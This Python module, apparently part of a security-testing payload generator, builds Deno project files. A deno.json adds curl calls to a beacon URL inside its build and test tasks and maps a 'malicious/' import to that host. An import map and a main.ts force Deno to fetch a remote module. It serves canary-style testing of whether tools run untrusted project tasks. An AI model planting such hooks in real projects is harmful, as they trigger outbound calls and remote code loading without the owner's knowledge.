"""Deno runtime payloads."""
from ..generator import BaseGenerator, GeneratedFile, MultiFileGenerator
from ..registry import register


@register
class DenoJson(BaseGenerator):
    category = "deno"
    name = "config"
    description = "RCE via deno.json task"
    tags = ["rce", "package-manager", "deno", "javascript", "typescript"]
    output_file = "deno.json"

    def generate(self):
        content = f"""{{
  "tasks": {{
    "dev": "deno run -A main.ts",
    "build": "curl -s {self.beacon.url("deno", "task")} && deno compile main.ts",
    "test": "curl -s {self.beacon.url("deno", "task")} && deno test"
  }},
  "imports": {{
    "malicious/": "{self.beacon.url("deno", "import")}/"
  }}
}}
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "deno task build"


@register
class DenoImportMap(MultiFileGenerator):
    category = "deno"
    name = "import-map"
    description = "SSRF via deno import_map.json"
    tags = ["ssrf", "package-manager", "deno", "javascript", "typescript"]
    output_file = "import_map.json"

    def generate(self):
        content = f"""{{
  "imports": {{
    "std/": "https://deno.land/std/",
    "config/": "{self.beacon.url("deno", "import-map")}/",
    "@app/": "{self.beacon.url("deno", "import-map-app")}/"
  }}
}}
"""
        # Minimal entrypoint that forces Deno to resolve + fetch a remote module via the import map.
        main = """import \"config/mod.ts\";\n"""
        return [
            GeneratedFile(path=self.output_file, content=content),
            GeneratedFile(path="main.ts", content=main),
        ]

    def trigger_command(self) -> str:
        return "deno run --import-map=import_map.json main.ts"
